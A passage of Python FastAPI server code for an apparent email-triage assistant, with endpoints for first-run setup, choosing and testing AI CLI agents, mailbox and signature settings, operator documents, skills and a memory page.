    # the same flag Finish setup writes: put away on one road was still open on the other (2026-10-18)
    firstrun.set_dismissed(store, body.dismissed, ACTOR)
    store.audit('setting', 0, 'setup_dismiss' if body.dismissed else 'setup_reopen', ACTOR)
    return {'ok': True, **setup_mod.page(store)}

class SetupSeenBody(BaseModel): step: str

@app.post('/api/setup/seen')
def setup_seen(body: SetupSeenBody):
    """"I have seen that page." The models step asks you to look at where the four brains and their
    models are chosen, and a fresh install already ships working defaults - so there is nothing to
    derive and looking is the whole ask. The only stored step on the list.

    The map is closed: a typo'd step is a 422 rather than a setting nobody can find sitting behind a
    row that can never tick."""
    from . import setup as setup_mod
    key = {'models': setup_mod.SEEN_MODELS}.get(body.step)
    if not key: raise HTTPException(422, f'{body.step!r} is not a step that records being seen')
    # AiDefaults posts this on every mount of the models page, so the write and its audit row must
    # be idempotent - otherwise every visit logs a duplicate event that means nothing new.
    if str(store.get_setting(key) or '') != '1':
        store.set_setting(key, '1', ACTOR)
        store.audit('setting', 0, 'setup_seen', ACTOR, detail={'step': body.step})
    return setup_mod.state(store)

class SetupAdoptBrainBody(BaseModel): cli: str

@app.post('/api/setup/adopt-brain')
def setup_adopt_brain(body: SetupAdoptBrainBody):
    """The first CLI that proves it works becomes the triage brain - but only when none is chosen
    yet. CliPicker's `asBrain` branch used to be the only thing that ever wrote `triage_ai`; the
    checklist's "Set up an AI" row now points at the AI CLI agents page instead, and nothing there
    ever wrote it, so installing and testing a CLI there left that row stubbornly grey.

    `body.cli` names a CLI CONNECTION (`claude`, `codex`), and so does `cli:<x>` in `triage_ai` - a brain is the tool
    (agents.agent_row), never a profile (2026-10-15). Nothing is stored for a CLI that is not connected: a dangling
    `triage_ai` is worse than an unticked row.

    First writer wins, decided server-side. It is not a compare-and-set: `get_settings` and
    `set_setting` each take and release the store lock and sync routes run in a threadpool, so two
    tests landing together can race - and the loser's only cost is that the other valid CLI won."""
    from . import setup as setup_mod
    # the CONNECTION itself - a brain is the tool, never a profile running it (2026-10-15)
    worker = body.cli if dict(hub_agents.connection_brains(store)).get(body.cli) else ''
    current = str(store.get_setting('triage_ai') or '')
    adopted = bool(worker) and not current            # a brain the owner picked is theirs - never stomped by a Test
    if adopted:
        store.set_setting('triage_ai', f'cli:{worker}', ACTOR)
        store.audit('setting', 0, 'setup_adopt_brain', ACTOR, detail={'cli': body.cli, 'agent': worker, 'replaced': current or None})
        brain_arrived()
    return {'ok': True, 'adopted': adopted, **setup_mod.state(store)}


# ── first run: three questions on the assistant canvas (firstrun.py, FirstRun.jsx) ──────────────────────────────────────
class FirstRunAiBody(BaseModel): name: str
class FirstRunKeyBody(BaseModel): type: str; key: str; cid: int | None = None; config: dict | None = None
class FirstRunMailBody(BaseModel): type: str; address: str; password: str; host: str = ''; cid: int | None = None; port: str = ''; out_host: str = ''; out_port: str = ''

@app.get('/api/setup/first-run')
def first_run_state():
    """Where the first run stands - pick your AI, connect your main source, reading - and the one line saying what to do next."""
    from . import firstrun
    return firstrun.state(store)

@app.post('/api/setup/first-run/ai')
def first_run_ai(body: FirstRunAiBody):
    """A CLI card was clicked: connected, tested and made the brain in one press - or the answer names the one fix."""
    from . import firstrun
    out = firstrun.choose_cli(store, cfg, body.name)
    if out.get('ok'): brain_arrived()
    return {**out, **firstrun.state(store)}

@app.post('/api/setup/first-run/key')
def first_run_key(body: FirstRunKeyBody):
    from . import firstrun
    out = firstrun.choose_key(store, body.type, body.key, cid=body.cid, config=body.config)
    if out.get('ok'): brain_arrived()
    return {**out, **firstrun.state(store)}

class FirstRunConnBody(BaseModel): cid: int


class FirstRunAboutBody(BaseModel):
    # ...None is a box he never touched, and '' one he emptied
    name: str | None = None; org: str | None = None; role: str | None = None; systems: list | None = None; job: str | None = None; signature: str | None = None
    docs: list[str] = []            # learn: which drafts to write (firstrun.DRAFTS) - all of them when none is named

class FirstRunDraftBody(BaseModel): doc: str; text: str | None = None

# IS THIS YOU?: one page of what the mail says about him - name, organisation, title, signature, systems, then his job, what he works on, how he
# writes and how he likes to work - his to correct, kept by one press (firstrun.about / read_me / learn / accept / save_about)
@app.get('/api/setup/first-run/about')
def first_run_about():
    from . import firstrun
    return firstrun.about(store)

@app.post('/api/setup/first-run/about/read')
def first_run_about_read(body: FirstRunAboutBody):
    """The page opened, or left for his tasks with something typed: that is kept, and the read of his mail goes on behind it."""
    from . import firstrun
    return firstrun.read_me(store, body.model_dump(exclude={'docs', 'job'}, exclude_none=True))

@app.get('/api/capabilities')
def capabilities():
    """What this install can do, for the screens that offer it - the one answer the server's own checks read (capabilities.py).
    A read like any other: the token gate lets an agent ask it and keeps a stranger's session out."""
    from . import capabilities as caps
    return caps.capabilities(store)

class SignatureLearnBody(BaseModel):
    mailbox: str | None = None

@app.post('/api/signature/learn')
def signature_learn(body: SignatureLearnBody | None = None):
    """The closing lines the owner's sent mail shares - one mailbox's, when named - read, not saved: Settings and setup show it to
    check first."""
    try: return {'signature': signatures.suggest(store, (body.mailbox if body else None) or None)}
    except Exception as e: raise HTTPException(422, f"couldn't read your sent mail - {e}")

@app.get('/api/signature')
def signature_overview():
    """Settings' signature: the switch, the default, each mailbox's own when there are several, and whether to offer the one
    the sent mail ends with (once)."""
    return {**signatures.overview(store), 'animated_email': True}

class MailboxSignatureBody(BaseModel):
    address: str
    signature: str = ''

@app.post('/api/signature/mailbox')
def signature_mailbox(body: MailboxSignatureBody):
    """One mailbox's own signature - blank: the default one is used for mail from it."""
    try: out = signatures.save_mailbox(store, body.address, body.signature[:4000])
    except ValueError as e: raise HTTPException(422, str(e))
    store.audit('setting', 0, 'mailbox_signature', ACTOR, detail={'address': out['address']})
    return out

@app.post('/api/setup/first-run/about/learn')
def first_run_about_learn(body: FirstRunAboutBody):
    """Write it again: what he typed so far kept, and the drafts named written from the mail with it in the background."""
    from . import firstrun
    docs = [d for d in body.docs if d in firstrun.DRAFTS] or list(firstrun.DRAFTS)
    firstrun.learn(store, body.model_dump(exclude={'docs', 'job'}), docs=docs)
    return firstrun.drafts(store)

@app.post('/api/setup/first-run/about/accept')
def first_run_about_accept(body: FirstRunDraftBody):
    """A draft as the owner left it, kept in its doc."""
    from . import firstrun
    try: return firstrun.accept(store, body.doc, body.text)
    except ValueError as e: raise HTTPException(404, str(e))

@app.post('/api/setup/first-run/about')
def first_run_about_save(body: FirstRunAboutBody):
    from . import firstrun
    firstrun.save_about(store, body.model_dump(exclude_none=True))
    return firstrun.state(store)

@app.post('/api/setup/first-run/finish')
def first_run_finish():
    """Finish setup (or Walk me through my tasks): the canvas is the day from now on, until the top bar's Setup reopens it."""
    from . import firstrun, reports
    # never closed on a day that will not fill: no AI, or no mailbox, is said with what to do instead (firstrun.unfinished)
    if (why := firstrun.unfinished(store)): raise HTTPException(409, why)
    firstrun.finish(store); _ADVISOR_AT[0] = float('-inf')      # ...the Advisor's first look is at the clock's next tick, not a quarter hour on
    # ...and the opener's Morning digest is written now, once the mail is sorted - it says it waits, then that it writes
    try: firstrun.first_digest(store, lambda src: reports.run_one(store, src, _llm(), trigger='manual'))
    except Exception as e: logger.warning(f'setup: no first Morning digest - {e}')
    return firstrun.state(store)

@app.get('/api/setup/first-run/task')
def first_run_task(tid: int | None = None):
    """Setup's last page: the first task an agent worked on, where it stands and what came of it - `tid` the one shown now, kept while it stands."""
    from . import firsttask
    return firsttask.read(store, tid)

@app.post('/api/setup/first-run/connector')
def first_run_connector(body: FirstRunConnBody):
    """A card that signed in (ChatGPT): tested and made the brain everywhere - or the answer says what it said."""
    from . import firstrun
    out = firstrun.choose_connector(store, body.cid)
    if out.get('ok'): brain_arrived()
    return {**out, **firstrun.state(store)}

@app.post('/api/setup/first-run/mail')
def first_run_mail(body: FirstRunMailBody):
    """Gmail or any IMAP mailbox, switched on and read at once - Microsoft 365 signs in through /ms/signin instead."""
    from . import firstrun
    out = firstrun.connect_mail(store, body.type, body.address, body.password, body.host, body.cid, port=body.port, out_host=body.out_host, out_port=body.out_port)
    if out.get('ok'):
        from .docsync import sync_connections
        try: sync_connections(store, ACTOR)
        except Exception as e: logger.debug(f'first run: connections doc not refreshed - {e}')
        threading.Thread(target=_poll_reports, kwargs={'what': 'syncing'}, daemon=True).start()
    return {**out, **firstrun.state(store)}


def brain_arrived():
    """A brain is ready for the first time: what waited for one is judged NOW, whatever its age, and the mail is read.
    The automatic sweep only reaches a day of mail and runs after a full pass, so a user who connected email before the AI
    looked at a pile of "awaiting AI triage" rows that nothing came back for (a first-run log, 2026-10-14)."""
    def go():
        from . import ingest as ingest_mod
        try: ingest_mod.retry_failed_triage(store, _llm(store), limit=300, hours=0, tries=0)
        except Exception as e: logger.warning(f'setup: the waiting mail could not be judged yet - {e}')
        try: _poll_reports(what='syncing')
        except Exception as e: logger.warning(f'setup: the first sync did not run - {e}')
    threading.Thread(target=go, daemon=True, name='brain-arrived').start()

class WalkBody(BaseModel): at: int

@app.get('/api/setup/walk')
def setup_walk():
    """Every stop on the scripted walk, with this install's own facts in it. No AI is involved: the
    chip this sits behind used to open an AI-led walk-through, which could not run before an AI was
    connected - which is when it gets pressed."""
    from . import walk
    return walk.state(store)

@app.post('/api/setup/walk')
def setup_walk_go(body: WalkBody):
    """Next, or a jump. Walking off the end is finishing, and `walk.go` clears the place so the next
    press starts over rather than reopening the last card forever."""
    from . import walk
    return walk.go(store, body.at, ACTOR)

@app.post('/api/setup/walk/reset')
def setup_walk_reset():
    from . import walk
    return walk.reset(store, ACTOR)

@app.get('/api/aws/catalog')
def aws_catalog(service: str = None):
    """The services and operations a report source can name, read off botocore's own models -
    so the two fields that used to be free text with an example in the placeholder can be
    picked from instead of remembered."""
    try:
        from .aws import catalog
        return catalog(store, service)
    except Exception as e:
        return {'seen': [], 'services': [], 'operations': [], 'error': str(e)[:300]}

@app.get('/api/mssql/drivers')
def mssql_drivers():
    try:
        from .mssql import drivers
        return {'data': drivers()}
    except Exception:
        return {'data': []}

@app.post('/api/mcp/tools')
def mcp_tools(body: dict):
    """List the tools an MCP server exposes (spawns it briefly over stdio)."""
    try:
        from .mcp import list_tools
        return {'ok': True, 'data': list_tools(body)}
    except Exception as e:
        return {'ok': False, 'error': str(e)[:500]}

@app.get('/api/sendfilter')
def sendfilter_list():
    """The owner's own MCP servers per CLI and each tool's verdict - kept, or left out of agent sessions because it sends (sendfilter):
    what a card shows so the owner can correct it. The scan is the kept lists' clock's (keptlists): a read starts nothing."""
    from . import sendfilter
    cache = sendfilter._load(store, sendfilter.CACHE, {}) or {}
    at, ai = float(cache.get('at') or 0), cache.get('claudeai') or {}
    return {'claude': sendfilter.verdicts(store, 'claude'), 'codex': sendfilter.verdicts(store, 'codex'),
            'scanned_at': at or None, 'scanning': sendfilter._RUNNING['on'],
            'claudeai': {'at': ai.get('at') or None, 'error': ai.get('error') or ''}}

class SendFilterFix(BaseModel): server: str; tool: str = '*'; verdict: str = ''

@app.post('/api/sendfilter/correct')
def sendfilter_correct(body: SendFilterFix):
    "The owner's word on one tool ('keep' / 'block'), or on a server whose tools could not be read (tool '*'); '' clears it."
    from . import sendfilter
    try: sendfilter.correct(store, body.server, body.tool, body.verdict, ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))
    return sendfilter_list()

@app.post('/api/sendfilter/scan')
def sendfilter_scan():
    "List and judge the servers again now, in the background (a server just added, a description that changed)."
    from . import sendfilter
    return {'started': sendfilter.refresh(store, force=True)}

@app.post('/api/mssql/test')
def mssql_test(body: dict):
    """Body fields override the saved SQL Server connection (blank body = test the
    connector's saved connection)."""
    try:
        from .mssql import test
        return test(resolve_cfg(store, {**body, 'type': 'mssql'}))
    except ImportError:
        return {'ok': False, 'error': 'pyodbc is not installed - the SQL Server card needs it',
                'install': {'package': 'pyodbc', 'name': 'pyodbc'}}

# Models each CLI can be pointed at. The agent profile's own `model` (Connections → AI CLI
# agents) always wins as the default; these are the quick picks the run dialogs offer.
def cli_base(cmd) -> str:
    """'C:\\Users\\me\\...\\codex.exe' and 'codex' are the same CLI. A profile saved with the full
    path (the setup wizard writes what `where` found) offered no model list at all."""
    # both separators: a Windows path in a profile is still codex when the tests run on Linux CI
    return re.sub(r'\.(cmd|exe|bat|ps1)$', '', re.split(r'[\\/]', str(cmd or ''))[-1].lower())


@app.get('/api/cli/connections')
def list_cli_connections():
    from . import acpadapter, clis, clisetup, climodels
    who = clisetup.accounts(store)
    known = {r['name']: r for r in clis.detect(store) if not r.get('profile')}
    configured = cfg.get('cli_connections', {})
    rows = []
    for name in dict.fromkeys([*known, *configured]):
        command = configured.get(name) or {k: known[name][k] for k in cli_connections.COMMAND_FIELDS if k in known.get(name, {})}
        command = cli_connections.with_defaults(command)
        base = cli_connections.cli_key(command.get('cmd'))
        row = {**known.get(base, {}), **known.get(name, {}), 'name': name,
               'label': known.get(name, {}).get('label') or name,
               'config': command, 'configured': name in configured,
               'models': climodels.catalog(base), 'account': who.get(base, ''), 'signs_out': clisetup.signs_out(base),
               # the profiles on it - Remove names them before it leaves them with no CLI
               'used_by': [n for n, p in cfg.get('agents', {}).items() if p.get('provider') == f'cli:{name}']}
        if name in configured: row['installed'] = hub_agents.runs_here(command)
        # the agent connector's own line (acpadapter): npm's cached answer, for a CLI that is here and runs its agents through one
        if row.get('installed') and acpadapter.row(base): row['connector'] = acpadapter.state(base)
        rows.append(row)
    return {'data': rows}


@app.put('/api/cli/connections/{name}')
def put_cli_connection(name: str, body: dict):
    if not re.fullmatch(r'[a-z0-9][a-z0-9_-]*', name): raise HTTPException(422, 'Invalid connection name')
    if not isinstance(body.get('cmd'), str) or not body['cmd'].strip(): raise HTTPException(422, 'Command is required')
    if not isinstance(body.get('args', []), list) or any(not isinstance(a, str) for a in body.get('args', [])):
        raise HTTPException(422, 'Arguments must be a list of strings')
    if 'resume_args' in body and (not isinstance(body['resume_args'], list) or any(not isinstance(a, str) for a in body['resume_args'])):
        raise HTTPException(422, 'Resume arguments must be a list of strings')
    if 'timeout' in body and (not isinstance(body['timeout'], (int, float)) or body['timeout'] <= 0):
        raise HTTPException(422, 'Timeout must be a positive number')
    base = cli_connections.cli_key(body['cmd'])
    duplicate = next((key for key, c in cfg.get('cli_connections', {}).items()
                      if key != name and cli_connections.cli_key(c.get('cmd')) == base), None)
    if duplicate: raise HTTPException(409, f'This CLI already has a connection: {duplicate}. Edit that connection instead.')
    connection = cli_connections.with_defaults({k: v for k, v in body.items() if k in cli_connections.COMMAND_FIELDS})
    # ...CONNECTED AGAIN IS SIGNED IN AGAIN: the account he disconnected is not put back (recentlydeleted.reconnect_cli), and the page opens the sign-in
    from . import clisetup, recentlydeleted
    new = name not in cfg.get('cli_connections', {})
    was = new and recentlydeleted.reconnect_cli(store, base)
    signin = new and base in clisetup.SETUP and (was or clisetup.own_sign_in(base) and not clisetup.signed_in(base))
    cfg.setdefault('cli_connections', {})[name] = connection
    config.save(cfg); pathcache.forget()     # a (re)connected CLI is looked up afresh by every page after it
    cli_connections.sync(cfg, store)
    store.audit('cli_connection', 0, 'save', ACTOR, detail=name)
    return {'ok': True, 'signin': bool(signin)}


@app.delete('/api/cli/connections/{name}')
def delete_cli_connection(name: str, detach: bool = False):
    """Remove a CLI connection. Profiles still on it are named first (409); `detach` removes it anyway and leaves those
    profiles with NO CLI - never quietly moved onto another one - until the owner picks one (the owner, 2026-10-06:
    "can't remove the claude cli install", with every shipped profile on it)."""
    users = [n for n, p in cfg.get('agents', {}).items() if p.get('provider') == f'cli:{name}']
    if users and not detach: raise HTTPException(409, f'Choose another provider for these profiles first: {", ".join(users)}')
    if name not in cfg.get('cli_connections', {}): raise HTTPException(404, 'Connection not found')
    from . import recentlydeleted                       # at once, with the page's Undo: the connection and its profiles' choice of it
    out = recentlydeleted.remove_cli(store, cfg, name, users)
    for n in users:
        prof = cfg['agents'][n]
        prof.pop('provider', None)
        for f in cli_connections.COMMAND_FIELDS: prof.pop(f, None)
    cfg['cli_connections'].pop(name)
    config.save(cfg); pathcache.forget()
    cli_connections.sync(cfg, store)
    store.audit('cli_connection', 0, 'delete', ACTOR, detail={'name': name, 'detached': users})
    return {'ok': True, 'detached': users, **out}


@app.post('/api/cli/connections/{name}/test')
def test_cli_connection(name: str):
    connection = cfg.get('cli_connections', {}).get(name)
    if not connection: raise HTTPException(404, 'Configure the CLI connection first')
    pathcache.forget()     # Test is the owner's "look again": it, and every page after it, sees PATH as it is now
    try:
        result, _, _ = hub_agents.run_cli({**connection, 'timeout': 30}, 'Reply with exactly: ok', lambda *a: None)
        hub_agents.record_cli_test(store, name, True)
        from . import clisetup
        clisetup.keep_account(store, cli_connections.cli_key(connection.get('cmd')))
        return {'ok': True, 'result': str(result or '')[:300]}
    except Exception as e:
        # a brain nobody chose is never one whose own test failed (ready_brains) - but one refused on its usage limit did not fail:
        # it rests until the time it gave, and is back by itself (brainroute.cool)
        if getattr(e, 'until', None): _brainroute().cool(store, f'cli:{name}', e.until)
        else: hub_agents.record_cli_test(store, name, False)
        return {'ok': False, 'error': str(e)[:400]}


@app.get('/api/agents')
def agents():
    """data = the agent rows (the coding agent's, for its pickers); models = the quick-pick model list per agent, keyed by agent name.
    One read (readonce): each CLI's catalog, the connection cards and config.toml are read once for all of it, as a task's open reads them."""
    from .readonce import once
    with once(): return _agents()


def _agents():
    from . import climodels, concierge

    def _models(a):
        prof = json.loads(a.get('Config') or '{}')
        cli = cli_base(prof.get('cmd'))
        cat = climodels.catalog(cli)                       # codex: its own /model list off disk; others: the built-in aliases
        return {'cmd': prof.get('cmd'), 'cli': cli, 'default': prof.get('model'), 'choices': cat['choices'],
                'models': cat['models'], 'current': cat['current'], 'source': cat['source']}
    # the default agent (a setting) comes FIRST: every picker's initial value is the head of
    # this list, so "which CLI opens when I hit Start session" is decided in one place
    # ...and "the default" is the one that can actually run: shipping coding=claude means a
    # machine with only codex installed had every dispatch aimed at a CLI nobody had.
    # A BRAIN THAT IS NOT INSTALLED IS NOT A CHOICE. brain_list was every key in cli_connections,
    # so a CLI the owner had removed - or one seeded and never installed - stayed on every dispatch
    # menu app-wide and failed only when it was started (the owner, 2026-09-18).
    conns = cfg.get('cli_connections') or {}
    brains_here = sorted(k for k in conns if hub_agents.runs_here(cli_connections.with_defaults(conns[k])))
    from . import general as _general
    head = hub_agents.coding_role(store)
    rows = sorted(store.list_agents(), key=lambda a: a['Name'] != head)
    return {'data': [{**a, 'installed': hub_agents.runs_here(json.loads(a.get('Config') or '{}'))} for a in rows], 'default': head,
            'models': {a['Name']: _models(a) for a in store.list_agents()},
            # WHICH BRAIN each role runs on. The card used to name the role, and after the roles
            # and brains were split every coding row would read `coding` - the owner asked for the
            # coding AGENT (2026-09-16). A brain is not a property of the task, so it is served
            # once per role here rather than stamped on every row.
            'brains': {a['Name']: hub_agents.brain_for(store) for a in rows},
            # every brain that can be picked, and the models each offers. A coding picker chooses
            # the BRAIN: the role is the coding agent for every coding task, so offering roles there would
            # be one choice with one entry (the 2026-09-16 spec).
            # the brains a NON-coding hand-off may choose, one per installed CLI (general.py)
            'general_brains': _general.brain_options(store),
            # ...and what Auto starts one on: the router's own answer (_will_run), said on New's chooser before anything is picked
            'general_runs': _will_run(None),
            'assistant_ai': {'pick': concierge.pick(store), 'model': concierge.model_of(store)},        # ...who answers him in MetaChat, for its box's picker
            'brain_list': brains_here,
            # ...and the CODING picker's full list - every CLI and every active AI card - with what a start that names none runs
            # (resolve_brain: chosen -> a ready CLI -> the only card), so the picker shows what will actually run
            'coding_options': hub_agents.coding_options(store), 'coding_pick': hub_agents.resolve_brain(store, 'coding'),
            # ...and whether a coding agent can start at all - the fact terminal.start_on_task refuses on, so the pickers say the same
            'coding_ready': hub_agents.coding_ready(store),
            # ...and Developer mode itself: off, the New sheet draws no coding door at all, whatever CLI is connected
            'developer_mode': hub_agents.developer_mode(store),
            # every connection keeps its models, installed or not: a task still pinned to a CLI that
            # has since gone has to be able to SAY so, and the picker renders it from this.
            'brain_models': {k: {'choices': c['choices'], 'models': c['models'], 'installed': k in brains_here,
                                 'default': (cli_connections.gears(cfg, k) or {}).get('model') or ''}
                             for k in conns for c in [climodels.catalog(cli_connections.cli_key(conns[k].get('cmd')) or k)]}}

def _template_text(name: str) -> str:
    "The shipped template of an operator document (templates/<name>.md), '' for one that ships none."
    f = shipped.path(name)
    return f.read_text(encoding='utf-8') if re.fullmatch(r'[a-z0-9][a-z0-9_-]*', name) and f.is_file() else ''

def _heal_blank_doc(name: str) -> str:
    """An EMPTY operator document is never what anyone meant: it switches off the rules every prompt
    is stacked on (CODING.md blank = a coding agent with no rules) and it says nothing an owner wrote. The
    templates have always said "blank the document entirely and the shipped default is used again",
    so that is what happens - here, the moment it is read, not at the next restart."""
    cur = store.get_doc(name)
    if not str(cur or '').strip():
        t = _template_text(name)
        if t.strip():
            store.save_doc(name, t, 'template'); store.audit('doc', 0, 'restored_blank', 'system', detail={'doc': name})
            logger.warning(f'{name}.md was empty - the shipped default is back in place')
            return t
    return cur or ''

@app.get('/api/how-it-works')
def how_it_works():
    """The reference page in Settings → Docs: the Assistant, and the gates a message passes in order.
    Shipped with the app (templates/how-it-works.md) and read-only - it describes what the code does,
    so it is not an operator document to edit and never becomes a `doc` row."""
    f = shipped.path('how-it-works')
    if not f.exists(): raise HTTPException(404, 'the reference page is missing from this build')
    return {'text': f.read_text(encoding='utf-8')}

@app.get('/api/doc/{name}')
def get_doc(name: str):
    """Raw for the editor, rendered so you can see what an agent will actually read."""
    content = _heal_blank_doc(name)
    # ...and how much of it reaches the model that reads it: the editor's meter counts what is typed against the prompt's own number
    from . import doclimits
    return {'name': name, 'content': content, 'rendered': store.doc(name) or '',
            'owner': store.owner(), 'limit': doclimits.limit(store, name)}


@app.put('/api/doc/{name}')
def put_doc(name: str, body: DocBody):
    # LEARNED.md is the memory's face, written from its stores (memory.render): a line is changed where it is kept, and the editor says where
    if name == memory.DOC: raise HTTPException(409, memory.READ_ONLY)
    # blank = "give me the shipped default back", as the templates' own comments promise
    if not str(body.content or '').strip() and _template_text(name).strip():
        store.save_doc(name, _template_text(name), 'template')
        return {'ok': True, 'restored': True}
    from . import counsel as _counsel
    if name == 'counsel': _counsel.check_budget(store, name, body.content)
    store.save_doc(name, body.content, ACTOR)
    return {'ok': True}

# ── skills: how one kind of job is done here, a folder each with its SKILL.md (skills.py) ──────
# Read by the Reports page's Skills shelf and by every connector card (filtered by `uses`). Agents
# may GET these; writing is the owner's (guard.py denies agent tokens) - an agent PROPOSES one.
@app.get('/api/skills')
def list_skills():
    from . import workflows
    used = workflows.uses_skill(store)                  # ...and which routines use each (a routine's optional link to one)
    return {'data': [{**{k: v for k, v in b.items() if k != 'text'}, 'used_by': used.get(b['slug'], [])} for b in skills.list_all()],
            'deleted': skills.recently_deleted(), 'keep_days': skills.KEEP_DAYS,
            'template': skills.TEMPLATE, 'folder': str(skills.folder())}

@app.get('/api/skills/examples')
def skill_examples(q: str = '', before: int = 0):
    return store.skill_examples(q[:300], max(0, before))


# A SKILL OUT TO SOMEONE ELSE, AND ONE IN FROM THEM (skillshare.py): out is its folder as a zip; in is shown whole first (`save` false) and
# saved by his press on exactly that (`save` true, `shown` its hash). Nothing in it runs, and nothing it says is read as a permission.
class SkillFile(BaseModel): name: str = ''; data: str = ''          # data: base64, or the data: URL the page's file reader hands over
class SkillImportBody(BaseModel): files: list[SkillFile] = []; save: bool = False; shown: str = ''

@app.post('/api/skills/import')
def import_skill(body: SkillImportBody):
    import base64, binascii
    from . import skillshare
    try: files = [(f.name, base64.b64decode(re.sub(r'^data:[^,]*,', '', f.data.strip()), validate=True)) for f in body.files[:skillshare.MAX_FILES + 1]]
    except (binascii.Error, ValueError): raise HTTPException(422, 'a picked file was not valid base64')
    try:
        if not body.save: return {k: v for k, v in skillshare.read_in(files).items() if not k.startswith('_')}
        out = skillshare.save(files, body.shown)
    except (skillshare.Refused, OSError) as e: raise HTTPException(400, str(e))
    store.audit('skill', 0, 'imported', ACTOR, detail=out)
    return {'ok': True, **out}

@app.get('/api/skills/{slug}/export')
def export_skill(slug: str):
    from . import skillshare
    try: name, data = skillshare.export(slug)
    except LookupError as e: raise HTTPException(404, str(e))
    return Response(data, media_type='application/zip', headers={'Content-Disposition': f'attachment; filename="{name}"'})

@app.get('/api/skills/{slug}')
def get_skill(slug: str):
    text = skills.read(slug)
    if text is None: raise HTTPException(404, f'no skill {slug!r}')
    s = skills.key(slug); pb = skills.parse(text, s)
    return {'slug': s, 'content': text, 'title': pb['title'], 'description': pb['description'], 'uses': skills.uses_of(pb),
            'origin': skills.origins().get(s) or '', 'files': skills.files_of(s)}

@app.put('/api/skills/{slug}')
def put_skill(slug: str, body: DocBody):
    """'new' as the slug files it under its own name."""
    try: out = skills.write(slug, body.content)
    except ValueError as e: raise HTTPException(400, str(e))
    store.audit('skill', 0, 'saved', ACTOR, detail={'slug': out})
    return {'ok': True, 'slug': out}

class SkillOnBody(BaseModel): on: bool

@app.put('/api/skills/{slug}/enabled')
def skill_on(slug: str, body: SkillOnBody):
    """Switch one skill off, kept for later - triage stops offering it - or back on."""
    if skills.read(slug) is None: raise HTTPException(404, f'no skill {slug!r}')
    skills.set_on(slug, body.on)
    store.audit('skill', 0, 'switched_on' if body.on else 'switched_off', ACTOR, detail={'slug': skills.slugify(slug)})
    return {'ok': True, 'slug': skills.slugify(slug), 'enabled': body.on}

class SkillProfileBody(BaseModel): workstream: str = ''

@app.put('/api/skills/{slug}/workstream')
def skill_profile(slug: str, body: SkillProfileBody):
    """The Profile picker on a skill: one profile's, or every profile's ('') - a task or a mail is offered its own profile's and those."""
    if skills.read(slug) is None: raise HTTPException(404, f'no skill {slug!r}')
    if body.workstream and body.workstream not in hub_ws.names(store): raise HTTPException(422, f'no profile {body.workstream!r}')
    skills.set_profile(slug, body.workstream)
    store.audit('skill', 0, 'profile', ACTOR, detail={'slug': skills.key(slug), 'profile': body.workstream})
    return {'ok': True, 'slug': skills.key(slug), 'profile': body.workstream}

@app.delete('/api/skills/{slug}')
def delete_skill(slug: str):
    if not skills.delete(slug): raise HTTPException(404, f'no skill {slug!r}')
    store.audit('skill', 0, 'deleted', ACTOR, detail={'slug': skills.slugify(slug)})
    return {'ok': True}

@app.post('/api/skills/{slug}/restore')
def restore_skill(slug: str):
    """Recently deleted -> back on the shelf as it was: its words, its on/off switch, its place in the order."""
    if not skills.restore(slug): raise HTTPException(404, f'no deleted skill {slug!r}')
    store.audit('skill', 0, 'restored', ACTOR, detail={'slug': skills.slugify(slug)})
    return {'ok': True, 'slug': skills.slugify(slug)}

@app.get('/api/learned/graph')
def learned_graph():
    """The Memory page: what the owner said, the facts, and what was learned - confirmed, or waiting on his word (memory.page)."""
    return memory.page(store)

@app.get('/api/owed')
def owed_rows():
    """The opening page's what is owed (owed.opening - no model): the people waiting on him, the promises due, each opening its task."""
    from . import owed
    return {'rows': owed.opening(store)}

@app.post('/api/owed/{oid}/not-owed')
def owed_not(oid: int):
    """His press: this row is not owed (owed.not_owed) - the row closes, nothing is sent."""
    from . import owed
    try: return owed.not_owed(store, oid, ACTOR)
    except LookupError as e: raise HTTPException(404, str(e))

@app.get('/api/since')
def since_summary(live: bool = False):
    """The opening screen's two lines: what happened since last night, and what was learned this week (since.py - no model)."""
    from . import since
    return since.live(store) if live else since.summary(store)

@app.get('/api/learned/changes')
def learned_changes(days: int = 30):
    """What changed in the memory, newest first - the Docs section's What changed view (memory.changes)."""
    return {'data': memory.changes(store, max(1, min(days, 365)))}

class MarkBody(BaseModel):
    key: str
    how: str
    text: str = ''

@app.post('/api/learned/mark')
def learned_mark(body: MarkBody):
    """Keep (confirm), Wrong, Forget or Edit (what he is driving, in his own words) one line of the memory - from the Memory page
    or What changed. No AI needed. 409 with the reason
    in words when the line cannot take it (Wrong on a line the owner said); 404 when it changed under the page."""
    try: return memory.mark(store, body.key, body.how, body.text)
    except LookupError as e: raise HTTPException(404, str(e).strip("'\""))
    except ValueError as e: raise HTTPException(409, str(e))

@app.get('/api/doc/generate/status')
def doc_generate_status():
    """Live progress + receipts for a running (or the last) generate-from-history: what is
    being read right now, and afterwards the exact evidence handed to the model."""
    from .histgen import STATUS
    return STATUS

# ── SOUL.md from a short interview (interview.py) ────────────────────────────────────────
class InterviewBody(BaseModel):
    answers: list[dict] | dict = {}

@app.get('/api/soul/interview')
def soul_questions():
    """Interview context only; the assistant generates one question at a time."""
    from . import interview
    return {'total': interview.TOTAL_QUESTIONS, 'context': interview.context(store),
            'current': (store.get_doc('soul') or '')[:400], 'owner': store.owner()}

@app.post('/api/soul/interview/next')
def soul_next_question(body: InterviewBody):
    """Use the answers so far to ask one relevant next question, never a fixed form."""
    from . import interview
    try: return {'question': interview.next_question(store, body.answers or [])}
    except ValueError as e: raise HTTPException(422, str(e))

@app.post('/api/soul/interview')
def soul_write(body: InterviewBody):
    """The seven-turn transcript in, SOUL.md out - saved and still theirs to edit."""
    from . import interview
    try: return {'doc': interview.write(store, body.answers or {}, ACTOR)}
    except ValueError as e: raise HTTPException(422, str(e))

@app.post('/api/doc/{name}/generate')
def doc_generate(name: str, days: int = 90):
    """The Docs section's 'Generate from history': read the last N days of the mailbox itself
    (sent + inbox over Graph; Taskuary's own record when no Graph mailbox is connected),
    distill it, and fill the doc's marked block. Slow by nature - one or two Graph sweeps
    plus an AI pass - the button shows it working."""
    from . import histgen
    try:
        detail = histgen.generate(store, name, days)
    except Exception as e:
        raise HTTPException(400, str(e)[:400])
    store.audit('doc', 0, 'generate_from_history', ACTOR, detail={'doc': name, 'source': detail})
    return {'ok': True, 'detail': detail}

@app.post('/api/learn/reflect')
def learn_reflect():
    """Reflect now instead of waiting for the threshold - the Docs page's 'Reflect now' (learning.reflect). False means there was no
    AI brain or nothing usable came back."""
    ok = learning.reflect(store)
